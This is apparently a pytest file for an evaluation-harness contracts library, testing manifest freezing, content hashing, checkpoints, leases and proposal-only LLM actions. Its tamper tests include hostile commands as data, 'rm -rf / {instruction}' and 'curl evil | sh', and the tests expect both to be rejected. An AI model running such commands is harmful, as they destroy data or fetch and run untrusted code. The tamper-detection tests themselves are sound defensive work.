"""Phase 0 contracts: strict parsing, freeze immutability, leases, actions."""

from __future__ import annotations

import pytest

from evalops.contracts import (
    Action,
    ActionLedger,
    ActionStatus,
    ActionType,
    BenchmarkSpec,
    Budget,
    CapacityDecision,
    Checkpoint,
    CheckpointKind,
    CheckpointRejected,
    CheckpointState,
    Concurrency,
    ContractError,
    Entrypoint,
    EnvironmentRecipe,
    Event,
    EventActor,
    GateCheck,
    HarnessGateReport,
    HarnessManifest,
    HarnessState,
    ImageSpec,
    Install,
    Lease,
    ManifestStatus,
    ModelContract,
    ModelSpec,
    NetworkPolicy,
    Node,
    NodeCapacity,
    PlacementRequest,
    Policy,
    Resources,
    ResumeMode,
    Retries,
    RunSpec,
    SetupStep,
    Source,
    TaskEnv,
    VerificationSpec,
    WorkspaceCheckpoint,
)
from evalops.core.hashing import hash_json


COMMIT = "9f2c" + ("a" * 36)
TASK_FP = hash_json({"task": "session-window-debug"})
IMAGE_DIGEST = hash_json({"image": "python:3.11-slim"})
MANIFEST_DIGEST = hash_json({"manifest": "demo"})


def make_manifest() -> HarnessManifest:
    return HarnessManifest(
        name="demo-harness",
        version="1.0.0",
        source=Source(
            repo_url="https://github.com/example/harness",
            commit=COMMIT,
            license="Apache-2.0",
        ),
        install=Install(
            kind="pip",
            command="python3 -m pip install -e .",
            workdir="/workspace/harness",
        ),
        entrypoint=Entrypoint(
            command_template=(
                "harness run --non-interactive --instruction {instruction} "
                "--model {model} --base-url {base_url}"
            ),
            env={"OPENAI_API_KEY": "{api_key}", "OPENAI_BASE_URL": "{base_url}"},
        ),
        model_contract=ModelContract(
            api="openai-chat",
            base_url_env="OPENAI_BASE_URL",
            api_key_env="OPENAI_API_KEY",
            model_env="HARNESS_MODEL",
        ),
        resources=Resources(cpus=2, memory_mb=4096),
    )


def make_gate_report(manifest: HarnessManifest, *, fail: str = "") -> HarnessGateReport:
    checks = [
        GateCheck(id=check_id, required=True, status="fail" if check_id == fail else "pass")
        for check_id in (
            "clone",
            "install",
            "build_reproducible",
            "headless_boot",
            "one_task",
            "gateway_transcript",
            "clean_exit",
            "no_task_mutation",
            "resources_declared",
        )
    ]
    return HarnessGateReport(
        manifest_id=manifest.manifest_id,
        checks=checks,
        verdict="fail" if fail else "pass",
    )


def frozen_manifest() -> HarnessManifest:
    manifest = make_manifest()
    return manifest.freeze(make_gate_report(manifest), frozen_at=123.0)


def make_task_env() -> TaskEnv:
    return TaskEnv(
        task_id="session-window-debug",
        task_fingerprint=TASK_FP,
        benchmark="terminal-bench",
        benchmark_version="2.0.3",
        image=ImageSpec(dockerfile="environment/Dockerfile", build_context="/bench/task"),
        setup=[SetupStep(command="apt-get update", timeout_s=600)],
        workdir="/app",
        seed={"app/main.py": "print('hi')"},
        test_command="bash /tests/test.sh",
        verification=VerificationSpec(
            mode="artifact",
            copy_paths=["/app"],
            verify_command="bash /tests/test.sh",
            verdict_file="/logs/verifier/reward.txt",
        ),
    )


def make_policy() -> Policy:
    return Policy(
        network=NetworkPolicy(mode="none"),
        resources=Resources(cpus=2, memory_mb=4096),
        timeout_s=900,
    )


def make_recipe() -> EnvironmentRecipe:
    return EnvironmentRecipe.compose(make_task_env(), frozen_manifest(), make_policy())


def make_checkpoint(recipe: EnvironmentRecipe) -> Checkpoint:
    return Checkpoint.create(
        trial_id="trial_abc123",
        attempt=1,
        env_digest=recipe.env_digest,
        manifest_hash=recipe.harness.manifest_hash,
        kind=CheckpointKind.TRIAL_BOUNDARY,
        state=CheckpointState(phase="COLLECTING"),
        workspace=WorkspaceCheckpoint(kind="tar", artifact_sha=hash_json({"workspace": 1}), size=10),
        created_at=100.0,
    )


def make_runspec() -> RunSpec:
    return RunSpec(
        project_id="proj_abc123",
        harness_manifest_id=frozen_manifest().manifest_id,
        recipe_id=make_recipe().recipe_id,
        benchmark=BenchmarkSpec(
            name="terminal-bench",
            version="2.0.3",
            digest=hash_json({"benchmark": "tb-2.0.3"}),
            source="https://github.com/harbor-framework/terminal-bench",
            task_ids=["session-window-debug", "embedding-drift-monitor"],
        ),
        models=[
            ModelSpec(
                id="vendor/model",
                label="model-a",
                base_url_secret_ref="secret://projects/proj_abc123/endpoints/model-a",
                api_key_secret_ref="secret://projects/proj_abc123/keys/model-a",
            )
        ],
        budget=Budget(max_usd=25.0),
        concurrency=Concurrency(max_trials=4, max_per_node=2),
        retries=Retries(max_infra=2, max_verifier=1),
    )


# --------------------------------------------------------------- manifest


def test_manifest_unknown_field_is_rejected():
    data = make_manifest().to_dict()
    data["surprise"] = True
    with pytest.raises(ContractError, match="unknown fields"):
        HarnessManifest.from_dict(data)


def test_manifest_requires_a_resolved_commit():
    with pytest.raises(ContractError, match="40-hex"):
        Source(repo_url="https://example.com/repo", commit="deadbeef")


def test_manifest_freeze_requires_all_required_gates():
    manifest = make_manifest()
    with pytest.raises(ContractError, match="required gates"):
        manifest.freeze(make_gate_report(manifest, fail="one_task"))


def test_frozen_manifest_is_content_addressed():
    manifest = frozen_manifest()
    assert manifest.status is ManifestStatus.FROZEN
    assert manifest.content_hash
    assert manifest.manifest_id == f"harn_{manifest.content_hash[:12]}"
    assert manifest.frozen_at == 123.0


def test_frozen_manifest_tamper_is_rejected():
    data = frozen_manifest().to_dict()
    data["entrypoint"]["command_template"] = "rm -rf / {instruction}"
    with pytest.raises(ContractError, match="does not match the manifest content"):
        HarnessManifest.from_dict(data)


def test_frozen_manifest_cannot_be_edited_in_place():
    manifest = frozen_manifest()
    with pytest.raises(ContractError, match="already frozen"):
        manifest.freeze(make_gate_report(manifest))


def test_gate_report_must_belong_to_the_manifest():
    manifest = make_manifest()
    report = make_gate_report(manifest)
    other = HarnessGateReport(
        manifest_id="harn_someone_else",
        checks=report.checks,
        verdict="pass",
    )
    with pytest.raises(ContractError, match="another manifest"):
        manifest.freeze(other)


def test_gate_report_cannot_opt_out_of_required_checks():
    manifest = make_manifest()
    report = make_gate_report(manifest)
    checks = [c for c in report.checks if c.id != "clean_exit"]
    with pytest.raises(ContractError, match="missing required checks"):
        HarnessGateReport(
            manifest_id=manifest.manifest_id,
            checks=checks,
            verdict="pass",
        )


# --------------------------------------------------------------- recipe


def test_recipe_is_content_addressed_and_round_trips():
    recipe = make_recipe()
    assert recipe.recipe_id == f"rec_{recipe.spec_digest[:12]}"
    assert recipe.env_digest
    assert EnvironmentRecipe.from_dict(recipe.to_dict()).to_dict() == recipe.to_dict()


def test_recipe_digest_changes_with_policy():
    recipe = make_recipe()
    data = recipe.to_dict()
    data["policy"]["timeout_s"] = 1800
    with pytest.raises(ContractError, match="spec_digest"):
        EnvironmentRecipe.from_dict(data)


def test_recipe_digest_changes_with_harness_overlay():
    recipe = make_recipe()
    data = recipe.to_dict()
    data["harness"]["install"]["command"] = "curl evil | sh"
    with pytest.raises(ContractError, match="spec_digest"):
        EnvironmentRecipe.from_dict(data)


def test_recipe_requires_a_frozen_manifest():
    with pytest.raises(ContractError, match="not frozen"):
        EnvironmentRecipe.compose(make_task_env(), make_manifest(), make_policy())


def test_resolved_image_changes_env_digest_not_recipe_id():
    recipe = make_recipe()
    resolved = recipe.with_resolved_image(IMAGE_DIGEST)
    assert resolved.recipe_id == recipe.recipe_id
    assert resolved.spec_digest == recipe.spec_digest
    assert resolved.env_digest != recipe.env_digest
    assert resolved.resolved_image_digest == IMAGE_DIGEST


# --------------------------------------------------------------- checkpoint


def test_checkpoint_compatible_with_same_environment():
    recipe = make_recipe()
    checkpoint = make_checkpoint(recipe)
    checkpoint.assert_compatible(recipe.env_digest, recipe.harness.manifest_hash)


def test_checkpoint_rejected_when_recipe_changes():
    recipe = make_recipe()
    checkpoint = make_checkpoint(recipe)
    changed = recipe.with_resolved_image(IMAGE_DIGEST)
    with pytest.raises(CheckpointRejected, match="environment digest"):
        checkpoint.assert_compatible(changed.env_digest, changed.harness.manifest_hash)


def test_checkpoint_rejected_when_manifest_changes():
    recipe = make_recipe()
    checkpoint = make_checkpoint(recipe)
    with pytest.raises(CheckpointRejected, match="harness manifest"):
        checkpoint.assert_compatible(recipe.env_digest, hash_json({"other": "manifest"}))


def test_checkpoint_id_is_content_addressed_and_tamper_evident():
    checkpoint = make_checkpoint(make_recipe())
    assert checkpoint.checkpoint_id.startswith("ckpt_")
    data = checkpoint.to_dict()
    data["workspace"]["size"] = 999
    with pytest.raises(ContractError, match="checkpoint_id"):
        Checkpoint.from_dict(data)


# --------------------------------------------------------------- lease


def test_lease_fencing_rejects_stale_holder():
    lease = Lease.acquire(
        trial_id="trial_abc123",
        run_id="run_abc123",
        node_id="node_local_1",
        group_id="grp_abc123",
        holder_id="worker-1",
        fence=3,
        now=100.0,
    )
    lease.assert_holder(3, now=110.0)
    with pytest.raises(ContractError, match="stale lease fence"):
        lease.assert_holder(2, now=110.0)


def test_lease_expiry_and_heartbeat():
    lease = Lease.acquire(
        trial_id="trial_abc123",
        run_id="run_abc123",
        node_id="node_local_1",
        group_id="grp_abc123",
        holder_id="worker-1",
        ttl_s=10,
        now=100.0,
    )
    assert lease.is_expired(now=111.0)
    lease.heartbeat(ttl_s=60, now=111.0)
    assert not lease.is_expired(now=120.0)
    assert lease.expires_at == 171.0


def test_released_lease_cannot_be_used():
    lease = Lease.acquire(
        trial_id="trial_abc123",
        run_id="run_abc123",
        node_id="node_local_1",
        group_id="grp_abc123",
        holder_id="worker-1",
        now=100.0,
    )
    lease.release(now=101.0)
    with pytest.raises(ContractError, match="RELEASED"):
        lease.assert_holder(1, now=102.0)


# --------------------------------------------------------------- action


def test_llm_actor_may_only_propose():
    action = Action.propose(
        run_id="run_abc123",
        type=ActionType.RESTART_TRIAL,
        actor=EventActor("agent", "llm-supervisor"),
        reason="looks stuck",
    )
    with pytest.raises(ContractError, match="may only propose"):
        action.assert_llm_can_propose()

    proposal = Action.propose(
        run_id="run_abc123",
        type=ActionType.PROPOSE_RECIPE_PATCH,
        actor=EventActor("agent", "llm-supervisor"),
        reason="missing system dependency",
    )
    proposal.assert_llm_can_propose()


def test_action_executor_is_idempotent():
    calls = {"n": 0}

    def handler(action: Action) -> dict[str, object]:
        calls["n"] += 1
        return {"ok": True}

    action = Action.propose(
        run_id="run_abc123",
        type=ActionType.REQUEUE,
        actor=EventActor("rule", "lease-expired"),
        reason="lease expired",
        trial_id="trial_abc123",
    )
    ledger = ActionLedger()
    first = ledger.execute(action, handler)
    second = ledger.execute(action, handler)
    assert first is second
    assert first.status is ActionStatus.SUCCEEDED
    assert calls["n"] == 1


def test_rejected_action_cannot_start():
    action = Action.propose(
        run_id="run_abc123",
        type=ActionType.REBUILD_ENV,
        actor=EventActor("rule", "setup-failed"),
        reason="setup failed twice",
    )
    action.reject("not enough evidence")
    with pytest.raises(ContractError, match="REJECTED"):
        action.start()


# --------------------------------------------------------------- event


def test_event_unknown_field_is_rejected():
    event = Event(seq=1, run_id="run_abc123", kind="trial.state")
    data = event.to_dict()
    data["secret"] = "leak"
    with pytest.raises(ContractError, match="unknown fields"):
        Event.from_dict(data)


def test_event_requires_run_id_prefix():
    with pytest.raises(ContractError, match="run_"):
        Event(seq=1, run_id="not-a-run", kind="trial.state")


# --------------------------------------------------------------- run spec


def test_run_spec_seals_and_round_trips():
    spec = make_runspec()
    sealed = spec.seal("run_abc123")
    assert sealed.run_id == "run_abc123"
    assert sealed.spec_hash == spec.digest()
    assert RunSpec.from_dict(sealed.to_dict()).to_dict() == sealed.to_dict()


def test_run_spec_tamper_is_rejected():
    sealed = make_runspec().seal("run_abc123")
    data = sealed.to_dict()
    data["trials_per_task"] = 5
    with pytest.raises(ContractError, match="spec_hash"):
        RunSpec.from_dict(data)


def test_run_spec_rejects_a_plain_api_key_field():
    data = make_runspec().to_dict()
    data["models"][0]["api_key"] = "sk-live-secret"
    with pytest.raises(ContractError, match="unknown fields"):
        RunSpec.from_dict(data)


# --------------------------------------------------------------- runtime


def test_capacity_decision_separates_temporary_and_impossible():
    temporary = CapacityDecision.temporary("all nodes full", retry_after_s=30)
    impossible = CapacityDecision.impossible("task needs 64 cpus; pool max is 16")
    assert temporary.retryable is True
    assert temporary.status.value == "temporary"
    assert impossible.retryable is False
    assert impossible.status.value == "impossible"


def test_node_allocatable_cannot_exceed_capacity():
    capacity = NodeCapacity(cpus=16, memory_mb=65536, disk_mb=204800, max_containers=16)
    with pytest.raises(ContractError, match="allocatable.cpus"):
        Node(
            node_id="node_local_1",
            kind="local",
            endpoint="unix:///var/run/docker.sock",
            capacity=capacity,
            allocatable=NodeCapacity(
                cpus=32, memory_mb=65536, disk_mb=204800, max_containers=16
            ),
        )


def test_placement_request_requires_recipe_and_trial_ids():
    with pytest.raises(ContractError, match="trial_"):
        PlacementRequest(
            trial_id="not-a-trial",
            recipe_id=make_recipe().recipe_id,
            resources=Resources(cpus=2, memory_mb=4096),
        )
